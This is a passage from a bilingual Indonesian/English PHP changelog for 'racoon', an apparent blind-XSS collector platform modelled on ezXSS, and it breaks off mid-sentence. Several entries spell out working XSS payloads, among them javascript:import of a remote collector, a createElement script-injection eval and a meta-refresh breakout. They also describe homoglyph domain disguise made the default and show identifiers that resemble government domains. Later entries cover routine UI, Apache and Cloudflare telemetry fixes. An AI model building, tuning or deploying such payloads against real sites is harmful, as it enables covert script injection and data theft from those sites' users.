dengan kutip tunggal pola ezXSS. Dua prasyarat eksekusi diperbaiki: p.php kini mengirim Access-Control-Allow-Origin: * pada respons script-nya (tanpa itu import() lintas-origin selalu diblokir browser — inilah sebab bukti eksekusi awal nol laporan), dan p.php mencatat probe ber-metode POST khusus kind=probe (ping connect-src yang dikirim browser sebagai POST sebelumnya tidak pernah tercatat). Tester diperbaiki di tiga titik: output tampil kini membuang placeholder {{TEST}} (hanya diisi testId sungguhan saat dijalankan di tester, bukan bocor ke hasil salin), baseUsed untuk penyuntikan testId mengikuti builderDomain termasuk shortboost, dan urutan assignment testId pada klik probe dibetulkan (sebelumnya id acak pada snippet dan id polling berbeda sehingga hit probe tidak pernah terhitung), plus klik otomatis untuk interaksi ping connect-src dan submit form-action di tester. Bukti eksekusi browser headless per vektor dengan marker unik per jenis: ke-11 vektor JS (script/image/svg/details/jquery/vue/link/createel/plain/inline/tt) terbukti memuat collector sungguhan dan tercatat sebagai laporan beacon bertest marker yang sama, dan ke-12 vektor No-JS tercatat sebagai laporan probe dengan probe=<direktif> yang sesuai (form-action terbukti submit event-nya terpicu dan request GET probe-nya adalah endpoint yang sama dengan 11 vektor No-JS lain yang tercatat). Output shortboost untuk domain drive.bgn.go.id terverifikasi menghasilkan javascript:import(\u0027//drⅳe.bgn.go.id\u0027). Seluruh artefak uji dibersihkan secara bedah (195 laporan payload uji, entri payload uji, akun uji; payload asli pengguna utuh), node --check dan php -l bersih, versi aset JS v20, status host 18 OK.',
            'en' => 'A wholesale overhaul of the racoon payload generators after the user proved almost every builder output did not actually execute the collector. buildSnippet was rewritten following the ezXSS patterns exactly (paraphrased from the user local install): payload domain d (identifier, or the callback URL when no identifier) with homoglyph shortboost applied to d for all types; imp = encJs("import(\u0027//d\u0027)"); script uses unquoted src=//d; image uses src=x (so the error handler reliably fires everywhere) with onerror=imp; svg onload=imp; details ontoggle=imp; jquery $.getScript("//d"); vue uses the vue2 branch (constructor.constructor) or the default _openBlock.constructor; link = javascript: + imp; createel without encoding yields javascript:eval(\u0027var a=document.createElement(\\\u0027script\\\u0027);a.src=\\\u0027//d\\\u0027;document.body.appendChild(a)\u0027) exactly like ezXSS and with b64/charcode yields javascript: + encJs(the createElement code) (previously racoon printed raw code with no eval and no javascript: prefix); plain uses {src:\u0027//d\u0027}; inline fetches the collector text from //d and appends it as a script (previously it fetched the probe URL which replies 204 empty, appending an empty script); tt uses single-quoted createScriptURL like ezXSS. Two execution prerequisites were fixed: p.php now sends Access-Control-Allow-Origin: * on its script responses (without it cross-origin import() is always blocked by the browser — this is why the first execution proof recorded zero reports), and p.php logs POST-method probes for kind=probe (browser pings for connect-src arrive as POST and were previously never recorded). The tester was fixed in three places: displayed output now strips the {{TEST}} placeholder (only filled with a real testId inside the tester, never leaked into copied output), the testId injection base follows builderDomain including shortboost, and the probe-click testId assignment order was corrected (previously the snippet and the polling used different random ids so probe hits never counted), plus automatic click/submit triggering for the ping and form-action interactions in the tester. Headless-browser execution proof per vector with a unique marker per type: all 11 JS vectors (script/image/svg/details/jquery/vue/link/createel/plain/inline/tt) proved to really load the collector and were recorded as beacon reports carrying the same test marker, and all 12 No-JS vectors were recorded as probe reports with their matching probe=<directive> (form-action proven by its submit event firing and its GET probe being the same endpoint as the other 11 recorded No-JS vectors). Shortboost output for the drive.bgn.go.id domain was verified to produce javascript:import(\u0027//drⅳe.bgn.go.id\u0027). All test artifacts surgically cleaned (195 test-payload reports, the test payload entry, the test user; user real payloads intact), node --check and php -l clean, JS asset v20, host status 18 OK.',
        ],
    ],
    [
        'date' => '2026-12-16',
        'tag' => 'ui',
        'title' => [
            'id' => 'Generator No-JS memakai format ezXSS //domain/*char + shortboost homoglyph',
            'en' => 'No-JS generators now use the ezXSS //domain/*char format + homoglyph shortboost',
        ],
        'body' => [
            'id' => 'Koreksi lanjutan yang dituntut pengguna dengan bukti screenshot: shortboost di racoon sebelumnya hanya mengubah URL callback menjadi absolut (http://) tanpa homoglyph apa pun pada generator No-JS, dan URL probe No-JS tetap berbentuk panjang p.php?slug=...&kind=probe&probe=...&test=... — bukan pola ezXSS. Kini generator No-JS racoon memakai format ezXSS persis: bila payload memiliki identifier domain, probe URLnya adalah //<domain>/*<char>?test=<...>, dengan char per direktif (i img-src, s style-src, m media-src, f font-src, r frame-src, o object-src, n manifest-src, p prefetch, c connect-src, v navigation, l preload, k form-action) dan domainnya diproses builderDomain() yang sama dengan mode JS — termasuk shortboost homoglyph (shortboostHost atas host identifier) bila opsi shortboost aktif, untuk semua jenis vektor JS maupun No-JS. Bila payload tidak memiliki identifier, URL probe lama via callback p.php tetap dipakai sebagai cadangan. canBoost kini dihitung dari hostname yang benar-benar berubah oleh shortboostHost (bukan lagi dari sekadar perubahan protokol URL), termasuk dari hostname identifier payload. Di sisi server, p.php kini me-route path /*<char> pada mode identifier ke pencatatan probe sesuai direktifnya lalu membalas 204, dan Apache host lokal mendapat aturan catch-all domain clone identifier ke mode identifier p.php untuk host apa pun (cermin Docker sudah memiliki catch-all yang setara); tanpa itu URL /*char pada domain clone akan 404 sebelum sampai ke p.php. Uji langsung: GET /*i dan /*v dengan Host domain identifier payload uji membalas 204 dan tercatat sebagai laporan probe img-src dan navigation pada payload tersebut; output builder dengan identifier drive.bgn.go.id terverifikasi menghasilkan //drⅳe.bgn.go.id/*i, /*v, dan /*k untuk img-src/navigation/form-action saat shortboost aktif (homoglyph iv percis pola ezXSS javascript:import(\u0027//drⅳe.bgn.go.id\u0027) pada mode JS); node --check dan php -l bersih, configtest Apache Syntax OK dan racoon-app aktif kembali, versi JS v21, payload dan akun uji dibersihkan secara bedah (payload asli pengguna termasuk bb13d267 utuh), status host 18 OK.',
            'en' => 'A further correction demanded by the user with screenshot evidence: racoon shortboost previously only turned the callback URL absolute (http://) with no homoglyph anywhere in the No-JS generators, and No-JS probe URLs stayed in the long p.php?slug=...&kind=probe&probe=...&test=... shape — not the ezXSS pattern. Racoon No-JS generators now use the exact ezXSS format: when the payload has an identifier domain, the probe URL is //<domain>/*<char>?test=<...>, with per-directive chars (i img-src, s style-src, m media-src, f font-src, r frame-src, o object-src, n manifest-src, p prefetch, c connect-src, v navigation, l preload, k form-action) and the domain processed by the same builderDomain() as JS mode — including homoglyph shortboost (shortboostHost over the identifier host) when the shortboost option is on, for JS and No-JS vectors alike. When the payload has no identifier, the old callback p.php probe URL remains as fallback. canBoost is now computed from hostnames that actually change under shortboostHost (no longer from a mere protocol absolutization), including the payload identifier hostname. On the server side, p.php now routes /*<char> paths in identifier mode to a probe log for the matching directive and replies 204, and the local host Apache gained a clone-identifier catch-all to p.php identifier mode for any host (the Docker mirror already had the equivalent catch-all); without it /*char URLs on a clone domain would 404 before reaching p.php. Live test: GET /*i and /*v with the test payload identifier Host replied 204 and were recorded as img-src and navigation probe reports on that payload; builder output with identifier drive.bgn.go.id was verified to produce //drⅳe.bgn.go.id/*i, /*v, and /*k for img-src/navigation/form-action with shortboost on (the iv homoglyph exactly like the ezXSS javascript:import(\u0027//drⅳe.bgn.go.id\u0027) JS-mode pattern); node --check and php -l clean, Apache configtest Syntax OK and racoon-app active again, JS asset v21, test payload and user surgically cleaned (user real payloads including bb13d267 intact), host status 18 OK.',
        ],
    ],
    [
        'date' => '2026-12-16',
        'tag' => 'ui',
        'title' => [
            'id' => 'Shortboost jadi pengaturan payload otomatis untuk semua payload baru',
            'en' => 'Shortboost is now an automatic payload setting for all new payloads',
        ],
        'body' => [
            'id' => 'Sesuai permintaan, teknik shortboost/homoglyph tidak lagi berupa saklar builder yang harus dihidupkan satu per satu untuk setiap payload. Kini shortboost adalah pengaturan payload yang tersimpan: payload_config() mengembalikan shortboost dengan default true untuk payload yang belum memiliki field tersebut (termasuk payload lama), kedua jalur pembuatan payload (create_quick dan form lengkap) menyimpannya true secara default, handler update/create form settings membaca checkbox shortboost dari panel Behaviour, dan checkbox baru \u0027payloads.shortboost_title/opt\u0027 (ID+EN) ditambahkan di panel itu. Di sisi builder, nilai tersebut diteruskan lewat __SPAS1_BUILDER.shortboost dan menjadi keadaan awal state.opts.shortboost beserta centang awal checkbox builder, sehingga payload baru (dan payload lama yang belum diatur) langsung menghasilkan URL homoglyph di semua vektor JS maupun No-JS tanpa disentuh pengguna; mengubahnya di builder tetap bisa untuk sesi itu dan menyimpan form settings mengunci pilihannya per payload. canBoost dihitung dari hostname yang benar-benar berubah di bawah shortboostHost (bukan lagi dari perubahan protokol semata) termasuk hostname identifier, sehingga label shortboost hanya tampil bila homoglyph benar-benar akan berubah. Uji langsung: payload baru dengan domain drive.bgn.go.id tersimpan dengan shortboost=true, halaman detailnya langsung mencetak output default <script src=//drⅳe.bgn.go.id> (JS v22) dengan checkbox builder tercentang dari konfigurasi payload dan checkbox settings tercentang, tanpa mengaktifkan apa pun secara manual; node --check dan php -l bersih, paritas i18n 1158/1158, payload dan akun uji dibersihkan secara bedah (payload asli bb13d267 utuh), status host 18 OK.',
            'en' => 'As requested, the shortboost/homoglyph technique is no longer a builder toggle to be switched on one by one for every payload. Shortboost is now a stored payload setting: payload_config() returns shortboost defaulting to true for payloads without the field (including legacy ones), both payload creation paths (create_quick and the full form) store it true by default, the settings update/create handlers read the shortboost checkbox from the Behaviour panel, and a new \u0027payloads.shortboost_title/opt\u0027 checkbox (ID+EN) was added there. In the builder, the value flows through __SPAS1_BUILDER.shortboost into the initial state.opts.shortboost and the builder checkbox initial state, so new payloads (and not-yet-configured legacy ones) immediately produce homoglyph URLs in every JS and No-JS vector without the user touching anything; toggling it in the builder still works for that session and saving the settings form locks the choice per payload. canBoost is computed from hostnames that actually change under shortboostHost (no longer from a mere protocol change), including the identifier hostname, so the shortboost label only shows when a homoglyph will really be produced. Live test: a new payload with domain drive.bgn.go.id was stored with shortboost=true, and its detail page immediately printed the default output <script src=//drⅳe.bgn.go.id> (JS v22) with the builder checkbox pre-checked from payload config and the settings checkbox checked, without manually enabling anything; node --check and php -l clean, i18n parity 1158/1158, test payload and user surgically cleaned (user real payload bb13d267 intact), host status 18 OK.',
        ],
    ],
    [
        'date' => '2026-12-16',
        'tag' => 'infra',
        'title' => [
            'id' => 'Urutan rule catch-all Apache diperbaiki: /dashboard tidak lagi menyajikan source collector',
            'en' => 'Apache catch-all rule order fixed: /dashboard no longer serves collector source',
        ],
        'body' => [
            'id' => 'Regresi yang ditemukan pengguna dari screenshot langsung: membuka /dashboard menampilkan source JavaScript collector. Penyebabnya terverifikasi di httpd.conf host lokal: aturan catch-all domain clone identifier ke p.php yang ditambahkan untuk probe /*<char> ditempatkan sebelum rule bersih ^sessions$ dan ^dashboard$, sehingga kedua path non-berkas itu selalu tertangkap catch-all lebih dulu dan terjawab source collector dalam mode identifier. Rule catch-all dipindahkan ke posisi setelah semua rule halaman bersih (reports/payloads/skyx/sessions/dashboard) dan sebelum fallback identifier khusus host racoon, dengan komentar wajib-urutan; cermin Docker tidak mengubah perilakunya karena catch-all di sana sudah berada di akhir setelah rule dashboard. Setelah configtest Syntax OK dan restart racoon-app: anon /dashboard, /sessions, /skyx, /payloads, /reports me-redirect ke gerbang /racoon sebagaimana mestinya, /racoon membalas 200, /dashboard saat login membalas HTML dashboard asli (bukan source collector), dan routing probe /*i dengan Host domain identifier tetap membalas 204. Status host 18 OK.',
            'en' => 'A regression found by the user from a live screenshot: opening /dashboard displayed the collector JavaScript source. The verified cause in the local host httpd.conf: the clone-identifier catch-all rule to p.php added for /*<char> probes was placed before the clean ^sessions$ and ^dashboard$ rules, so both non-file paths were always captured by the catch-all first and answered with collector source in identifier mode. The catch-all rule was moved to after all clean page rules (reports/payloads/skyx/sessions/dashboard) and before the racoon-host-specific identifier fallback, with a must-stay-after comment; the Docker mirror needed no behavior change because its catch-all already sits at the end after the dashboard rule. After a Syntax OK configtest and racoon-app restart: anonymous /dashboard, /sessions, /skyx, /payloads, /reports redirect to the /racoon gate as expected, /racoon replies 200, logged-in /dashboard replies real dashboard HTML (not collector source), and /*i probe routing with an identifier Host still replies 204. Host status 18 OK.',
        ],
    ],
    [
        'date' => '2026-12-16',
        'tag' => 'infra',
        'title' => [
            'id' => 'Library ssl/shortboost ditanam sebagai sumber tunggal ekosistem racoon',
            'en' => 'The ssl/shortboost library is now embedded as racoon single source',
        ],
        'body' => [
            'id' => 'Sesuai permintaan pengguna, library upstream https://github.com/ssl/shortboost kini tertanam di ekosistem racoon sebagai sumber tunggal, menggantikan peta SB_MAP salinan parsial yang tertanam di payload-builder.js. File data upstream (README.md tabel karakter, representations.txt, combos.txt, buyable-tlds.txt) disalin verbatim ke assets/shortboost/ dengan catatan SOURCE.md; script generator baru ops/build-shortboost.php mem-parsing tabel README upstream (164 representasi; per representasi dipilih karakter huruf-kecil bila tersedia agar sama dengan pilihan ezXSS seperti iv->ⅳ dan ij->ĳ) dan mengenerate assets/shortboost.js (window.__SHORTBOOST_MAP/KEYS) serta lib/shortboost-data.php, keduanya idempoten (hash berkas tidak berubah pada run kedua). Builder kini memuat assets/shortboost.js sebelum payload-builder.js (v23) dan memakai peta eksternal itu untuk shortboostHost di semua generator JS maupun No-JS. Di sisi server, library PHP baru lib/shortboost.php menyediakan shortboost_host() (boost), shortboost_unboost() (balik), dan shortboost_normalize_host() (dekode punycode murni RFC 3492 tanpa dependensi ekstensi intl, dengan idn_to_utf8 bila tersedia, lalu unboost) yang dipakai p.php pada pencocokan identifier mode ezXSS — sehingga request dengan Host homoglyph/punycode-nya (mis. xn--dapi-0t6c.bgn.go.id untuk d㋎api.bgn.go.id) tetap menemukan payload yang identifier-nya devapi.bgn.go.id, termasuk root //domain yang sebelumnya hanya terlayani untuk host dashboard. Apache host lokal juga mendapat rule root domain clone khusus (host selain racoon/127.0.0.1/localhost) ke mode identifier p.php, setelah semua rule halaman bersih. Uji langsung: generator idempoten (md5 sama); lib PHP menghasilkan drⅳe.bgn.go.id dan d㋎api.bgn.go.id yang benar serta menormalkan xn--dapi-0t6c.bgn.go.id kembali ke devapi.bgn.go.id dan xn--mnchen-3ya.de ke münchen.de; halaman detail payload uji (identifier devapi.bgn.go.id, shortboost otomatis dari pengaturan payload) langsung mencetak <script src=//d㋎api.bgn.go.id>, javascript:import(\u0027//d㋎api.bgn.go.id\u0027), dan probe No-JS //d㋎api.bgn.go.id/*i?test= tanpa menyentuh saklar apa pun; GET / dengan Host punycode homoglyph maupun ASCII menyajikan collector payload bb13d267 (RAC_PID terverifikasi), GET /*i membalas 204, dan /dashboard tetap terproteksi di belakang gerbang login; payload dan akun uji dibersihkan secara bedah (payload asli bb13d267 utuh), node --check dan php -l bersih, status host 18 OK.',
            'en' => 'As requested by the user, the upstream https://github.com/ssl/shortboost library is now embedded in the racoon ecosystem as the single source, replacing the partial copied SB_MAP that was inlined in payload-builder.js. The upstream data files (README.md character table, representations.txt, combos.txt, buyable-tlds.txt) are vendored verbatim into assets/shortboost/ with a SOURCE.md note; a new generator script ops/build-shortboost.php parses the upstream README table (164 representations; per representation the lowercase variant is preferred when listed, matching ezXSS choices such as iv->ⅳ and ij->ĳ) and generates assets/shortboost.js (window.__SHORTBOOST_MAP/KEYS) and lib/shortboost-data.php, both idempotently (file hashes unchanged on a second run). The builder now loads assets/shortboost.js before payload-builder.js (v23) and uses that external map for shortboostHost in all JS and No-JS generators. On the server side, a new PHP library lib/shortboost.php provides shortboost_host() (boost), shortboost_unboost() (reverse), and shortboost_normalize_host() (pure RFC 3492 punycode decoding with no intl extension dependency, using idn_to_utf8 when available, then unboosting) used by p.php in ezXSS identifier-mode matching — so requests whose Host is the homoglyph/punycode form (e.g. xn--dapi-0t6c.bgn.go.id for d㋎api.bgn.go.id) still find the payload whose identifier is devapi.bgn.go.id, including the //domain root which previously only worked for dashboard hosts. The local host Apache also gained a dedicated clone-domain root rule (any host other than racoon/127.0.0.1/localhost) into p.php identifier mode, after all clean page rules. Live test: idempotent generation (identical md5); the PHP library produces drⅳe.bgn.go.id and d㋎api.bgn.go.id correctly and normalizes xn--dapi-0t6c.bgn.go.id back to devapi.bgn.go.id and xn--mnchen-3ya.de to münchen.de; a test payload detail page (identifier devapi.bgn.go.id, shortboost automatic from payload setting) immediately printed <script src=//d㋎api.bgn.go.id>, javascript:import(\u0027//d㋎api.bgn.go.id\u0027), and the No-JS probe //d㋎api.bgn.go.id/*i?test= without touching any toggle; GET / with punycode homoglyph and ASCII hosts served the bb13d267 collector payload (RAC_PID verified), GET /*i replied 204, and /dashboard stayed behind the login gate; test payload and user surgically cleaned (user real payload bb13d267 intact), node --check and php -l clean, host status 18 OK.',
        ],
    ],
    [
        'date' => '2026-12-16',
        'tag' => 'ui',
        'title' => [
            'id' => 'Konsol racoonwanWAF: loading screen dipasang, tombol Kembali ke racoon dihapus',
            'en' => 'racoonwanWAF console: loading screen installed, Back-to-racoon button removed',
        ],
        'body' => [
            'id' => 'Dua perbaikan konsol racoonwanWAF (waf.php) sekaligus. Pertama, loading screen yang selama ini hanya ada di aplikasi utama racoon (layout.php) kini terpasang juga di konsol WAF: markup #racoon-task-loader dengan ikon resmi racoonwan (assets/racoonwan-icon.png) dan noscript fallback dimasukkan tepat setelah <body>, dan JavaScript loader yang sama persis perilakunya dengan layout utama dipasang sebelum </body> — sembunyi saat load dengan minimum tampil 450ms lalu fade 350ms dan elemen dihapus, tampil lagi saat klik tautan internal dan submit form biasa (bukan form AJAX), timeout pengaman 3,5-4 detik, penanganan pageshow/bfcache. CSS-nya tidak perlu diubah karena konsol sudah memuat style.css yang memuat aturan .task-loader dan animasi rac-blink yang sama. Kedua, tombol sidebar \u0027Kembali ke racoon\u0027 dihapus sesuai permintaan: tautan itu mengarah ke root https://racoon.domainkamu.com/ yang memang menyajikan collector JS, sehingga mengkliknya menampilkan source collector mentah di tab baru. Source collector pada root host publik memang tetap terlayani untuk pemuatan script (memang itu cara payload dimuat), tetapi konsol tidak lagi mengirim pengguna ke sana. Uji: screenshot Chromium headless halaman telemetri WAF (dengan virtual-time budget kecil) menunjukkan backdrop frosted loader dengan ikon racoonwan berkedip di tengah layar; setelah load selesai loader terhapus dari DOM; HTML hasil render kini mengandung nol kemunculan teks/link Kembali ke racoon dan link root racoon, sementara markup loader tetap ada; php -l bersih; akun uji sementara (termasuk promosi admin sementara untuk membuka konsol) dibersihkan dan daftar akun kembali admin/analis/operator; status host 18 OK.',
            'en' => 'Two racoonwanWAF console (waf.php) fixes at once. First, the loading screen that previously existed only in the main racoon app (layout.php) is now also installed in the WAF console: the #racoon-task-loader markup with the official racoonwan icon (assets/racoonwan-icon.png) and a noscript fallback right after <body>, and the exact same loader JavaScript behavior as the main layout before </body> — hides on load after a 450ms minimum display with a 350ms fade and element removal, re-shows on internal link clicks and plain form submits (not AJAX forms), 3.5-4s safety timeouts, pageshow/bfcache handling. Its CSS needed no change because the console already loads style.css which carries the same .task-loader rules and rac-blink animation. Second, the sidebar \u0027Back to racoon\u0027 button was removed as requested: that link pointed at the https://racoon.domainkamu.com/ root which serves the collector JS, so clicking it showed raw collector source in a new tab. The collector source on the public root remains served for script loading (that is how payloads load), but the console no longer sends users there. Test: a headless Chromium screenshot of the WAF telemetry page (with a small virtual-time budget) shows the loader frosted backdrop with the blinking racoonwan icon centered; after load completes the loader is removed from the DOM; rendered HTML now contains zero occurrences of the Back-to-racoon text/link and the racoon root link, while loader markup remains; php -l clean; the temporary test account (including a temporary admin promotion to open the console) was cleaned up and the account list is back to admin/analis/operator; host status 18 OK.',
        ],
    ],
    [
        'date' => '2026-12-16',
        'tag' => 'infra',
        'title' => [
            'id' => 'Telemetri Cloudflare pindah ke GraphQL firewallEventsAdaptive',
            'en' => 'Cloudflare telemetry moved to GraphQL firewallEventsAdaptive',
        ],
        'body' => [
            'id' => 'Penyebab \u0027No route for that URI\u0027 pada tab Telemetri & Alur ditemukan dan diperbaiki: kode lama memanggil endpoint REST GET /zones/{zone_id}/firewall/events yang sudah dihapus Cloudflare. Panggilan tersebut diganti ke GraphQL Analytics API di https://api.cloudflare.com/client/v4/graphql dengan dataset firewallEventsAdaptive (query viewer.zones.firewallEventsAdaptive dengan filter datetime_geq/datetime_leq 24 jam terakhir, limit 1000, orderBy datetime_DESC; field datetime/action/source/clientIP/clientRequestHTTPHost/clientRequestPath/clientRequestQuery/rayName/userAgent/clientCountryName/clientAsn), melalui helper POST baru waf_cf_post_json(); agregasi per hostname kini membaca clientRequestHTTPHost/clientRequestPath dari hasil GraphQL (dengan fallback kunci lama). Pencarian zone ID via REST zones?name tidak berubah. Uji langsung dengan token yang ada (nilainya tidak pernah ditampilkan): endpoint GraphQL menjawab dan kesalahan \u0027No route for that URI\u0027 hilang total dari halaman telemetri; pesan yang tersisa kini spesifik dan jujur — token yang dipakai (token tunnel/DNS di ~/.config/cloudflare/racoon-api.env) tidak memiliki izin com.cloudflare.api.account.zone.analytics.read untuk zone ini. Agar angka firewall events Cloudflare ikut terisi, pemilik token perlu menambahkan izin Zone Analytics Read (zone domainkamu.com) pada token di dashboard Cloudflare atau membuat token read-only baru dengan izin Zone.Zones.Read + Zone.Analytics.Read lalu menulisnya sendiri ke CF_API_TOKEN di berkas env tersebut (tidak pernah lewat chat). php -l bersih; akun uji admin sementara dibersihkan; status host 18 OK.',
            'en' => 'The cause of \u0027No route for that URI\u0027 on the Telemetry & Flows tab was found and fixed: the old code called the REST GET /zones/{zone_id}/firewall/events endpoint that Cloudflare has removed. That call is replaced with the GraphQL Analytics API at https://api.cloudflare.com/client/v4/graphql using the firewallEventsAdaptive dataset (query viewer.zones.firewallEventsAdaptive with datetime_geq/datetime_leq filters for the last 24 hours, limit 1000, orderBy datetime_DESC; fields datetime/action/source/clientIP/clientRequestHTTPHost/clientRequestPath/clientRequestQuery/rayName/userAgent/clientCountryName/clientAsn), through a new waf_cf_post_json() POST helper; per-hostname aggregation now reads clientRequestHTTPHost/clientRequestPath from GraphQL results (with old-key fallbacks). Zone ID lookup via REST zones?name is unchanged. Live test with the existing token (its value never displayed): the GraphQL endpoint answers and the \u0027No route for that URI\u0027 error is completely gone from the telemetry page; the remaining message is now specific and honest — the token in use (the tunnel/DNS token in ~/.config/cloudflare/racoon-api.env) lacks the com.cloudflare.api.account.zone.analytics.read permission for this zone. For Cloudflare firewall-event numbers to populate, the token owner needs to add Zone Analytics Read permission (zone domainkamu.com) to the token in the Cloudflare dashboard or create a new read-only token with Zone.Zones.Read + Zone.Analytics.Read and write it himself into CF_API_TOKEN in that env file (never through chat). php -l clean; temporary admin test account cleaned up; host status 18 OK.',
        ],
    ],
    [
        'date' => '2026-12-16',
        'tag' => 'infra',
        'title' => [
            'id' => 'Probe publik /*<char> terhubung: navigation homoglyph kini tembus tunnel',
            'en' => 'Public /*<char> probes connected: homoglyph navigation now reaches the tunnel',
        ],
        'body' => [
            'id' => 'Koreksi atas klaim sebelumnya setelah pengguna membuktikan dengan contoh ezXSS \u0027"><meta http-equiv="refresh" content="0;url=//x🅍.s㎩s1.my.id/*v"><x="\u0027 bahwa racoon tidak bisa mengeksekusinya: output builder racoon untuk kombinasi breakout+openTag+shortboost+navigation pada identifier xss.domainkamu.com memang sudah persis pola itu, tetapi URL publiknya mati di tepi tunnel — GET https://racoon.domainkamu.com/*v membalas 404 dari catch-all ingress, sehingga probe tidak pernah sampai ke server. Diperbaiki di dua lapisan: (1) tabel ingress tunnel remotely-managed di ops/cf-tunnel-remote.py ditambah rule ^/\\*[a-z]$ untuk host racoon.domainkamu.com ke blind lane 127.0.0.1:18081 sebelum catch-all 404, diterapkan lewat PUT Cloudflare API (script mencadangkan konfigurasi lama ke /tmp/opencode/cf-tunnel-config-backup.json, lalu 7 rule aktif terverifikasi dari respons PUT); blind lane sendiri sudah me-route semua path GET/HEAD host racoon ke origin (route racoon-root), dan origin menangani /*<char> lewat routing probe p.php. Tabel rute di docs/PRA-LAUNCH.md bagian 4 diselaraskan. Uji langsung sesudah PUT: GET publik /*v dan /*i membalas 204 dan tercatat sebagai laporan probe navigation dan img-src; GET /dashboard publik tetap 404 dari edge (lockdown tidak berubah); output builder untuk kombinasi breakout+openTag+shortboost pada identifier xss.domainkamu.com terverifikasi persis \u0027"><meta http-equiv="refresh" content="0;url=//x🅍.s㎩s1.my.id/*v?test="><x="\u0027. Laporan probe uji, payload uji, dan akun uji dibersihkan secara bedah; status host 18 OK.',
            'en' => 'A correction to earlier claims after the user proved with the ezXSS example \u0027"><meta http-equiv="refresh" content="0;url=//x🅍.s㎩s1.my.id/*v"><x="\u0027 that racoon could not execute it: the racoon builder output for the breakout+openTag+shortboost+navigation on identifier xss.domainkamu.com was already exactly that pattern, but its public URL died at the tunnel edge — GET https://racoon.domainkamu.com/*v replied 404 from the ingress catch-all, so the probe never reached the server. Fixed at two layers: (1) the remotely-managed tunnel ingress table in ops/cf-tunnel-remote.py gained a ^/\\*[a-z]$ rule for host racoon.domainkamu.com to the blind lane 127.0.0.1:18081 before the 404 catch-all, applied via the Cloudflare API PUT (the script backed up the previous config to /tmp/opencode/cf-tunnel-config-backup.json, then 7 rules verified active from the PUT response); the blind lane itself already routes all GET/HEAD racoon-host paths to the origin (racoon-root route), and the origin handles /*<char> through p.php probe routing. The route table in docs/PRA-LAUNCH.md section 4 was aligned. Live test after the PUT: public GET /*v and /*i reply 204 and were recorded as navigation and img-src probe reports; public GET /dashboard still replies 404 at the edge (lockdown unchanged); builder output for breakout+openTag+shortboost on identifier xss.domainkamu.com was verified to be exactly \u0027"><meta http-equiv="refresh" content="0;url=//x🅍.s㎩s1.my.id/*v?test="><x="\u0027. Test probe reports, test payload, and test user surgically cleaned; host status 18 OK.',
        ],
    ],
    [
        'date' => '2026-12-16',
        'tag' => 'ui',
        'title' => [
            'id' => 'Homoglyph shortboost terverifikasi pada payload lama dan snippet template',
            'en' => 'Shortboost homoglyph verified on legacy payloads and the snippet template',
        ],
        'body' => [
            'id' => 'Verifikasi ulang atas pertanyaan pengguna mengapa homoglyph disebut tidak diterapkan, pada jalur persis yang dipakai pengguna: payload lama tanpa field shortboost sama sekali (disimulasikan dari payload baru dengan field dihapus dari data tersimpan, sama seperti payload lama pengguna). Hasilnya dari halaman detail sungguhan: konfigurasi __SPAS1_BUILDER memuat shortboost:true dari default payload_config, checkbox settings shortboost tercentang, checkbox builder tercentang dari nilai konfigurasi, dan output default builder langsung <script src=//d㋎api.bgn.go.id> untuk identifier devapi.bgn.go.id — homoglyph ev->㋎ dari data ssl/shortboost, tanpa menyentuh saklar apa pun. Satu tempat yang masih tertinggal tidak ter-boost ditemukan dan diperbaiki sekalian: contoh snippet statis #snippet-template di bawah form settings kini juga memakai host yang di-boost lewat lib/shortboost.php bila pengaturan shortboost payload aktif (terverifikasi menghasilkan racoon.s㎩s1.my.id pada host aplikasi lokal). Payload dan akun uji dibersihkan secara bedah (payload asli pengguna bb13d267 utuh), php -l bersih, status host 18 OK.',
            'en' => 'A re-verification for the user question why the homoglyph was said to be unapplied, on the exact path the user uses: a legacy payload with no shortboost field at all (simulated from a new payload by deleting the field from stored data, just like the user legacy payload). Results from the real detail page: the __SPAS1_BUILDER config carries shortboost:true from the payload_config default, the settings shortboost checkbox is checked, the builder checkbox is checked from config value, and the builder default output is immediately <script src=//d㋎api.bgn.go.id> for identifier devapi.bgn.go.id — the ev->㋎ homoglyph from the ssl/shortboost data, without touching any toggle. One remaining spot that was not yet boosted was found and fixed as well: the static #snippet-template example under the settings form now also uses the boosted host via lib/shortboost.php when the payload shortboost setting is on (verified to produce racoon.s㎩s1.my.id for the local app host). Test payload and user surgically cleaned (user real payload bb13d267 intact), php -l clean, host status 18 OK.',
        ],
    ],
    [
        'date' => '2026-12-16',
        'tag' => 'ui',
        'title' => [
            'id' => 'URL bersih untuk semua halaman manusia (tanpa .php)',
            'en' => 'Clean URLs for all human pages (no .php)',
        ],
        'body' => [
            'id' => 'Sesuai permintaan, identitas .php disembunyikan dari URL semua halaman manusia racoon. Route bersih baru (rewrite internal ke file .php) ditambahkan di Apache host lokal dan cermin Docker untuk proxy, flows, nexus, plugins, desktop, tools, waf, pengaturan, admin, profil, alerts, apikeys, audit, notes, terminal, dan racoonwan — selain yang sudah bersih sebelumnya (dashboard, payloads, reports, sessions, skyx, racoon). Ketikan GET/HEAD langsung ke <halaman>.php diarahkan 302 ke bentuk bersihnya dengan guard THE_REQUEST anti-loop yang sama seperti /skyx.php (request POST tidak dialihkan sehingga form tetap bekerja). DirectorySlash dimatikan di blok Directory kedua konfigurasi karena direktori fisik nexus/ dan tools/ di repo membuat Apache me-redirect /nexus dan /tools ke bentuk slash sebelum rewrite sempat berjalan; tanpa itu kedua URL bersih itu sekarang terlayani langsung. Endpoint mesin (api.php JSON Bearer, avatar, beacon/p, skyx_stream/download/terminal_input, tester_status, nexus_download, delete_report) sengaja tetap .php karena dilayani sebagai endpoint, bukan alamat yang dikunjungi manusia. Link navigasi utama dan dropdown profil di layout.php (termasuk racoonWAF yang kini /waf) serta tautan flows/desktop/terminal di skyx.php dan redirect terminal.php kini memakai bentuk bersih; kunci aktif $active tetap dibandingkan dengan nama berkas .php karena SCRIPT_NAME internal tidak berubah. Command palette kini mengumpulkan semua tautan topnav (bukan hanya yang berakhiran .php) sehingga label kanannya bersih semua (/waf, proxy, flows, nexus, plugins, skyx, desktop). Uji langsung: anon /<halaman> me-redirect ke gerbang login dan /<halaman>.php me-redirect ke bentuk bersih untuk semua halaman baru; saat login /proxy /flows /nexus /plugins /desktop /tools /pengaturan /profil /alerts /apikeys /notes membalas 200, /waf membalas 403 untuk akun non-admin (route terlayani, memang khusus admin), /terminal mengikuti redirectnya ke /desktop 200; screenshot palette Ctrl+K menunjukkan label tanpa .php sama sekali; halaman /skyx hasil render mengandung nol href berakhiran .php di navigasinya. Akun uji dibersihkan; configtest Apache Syntax OK dan racoon-app aktif 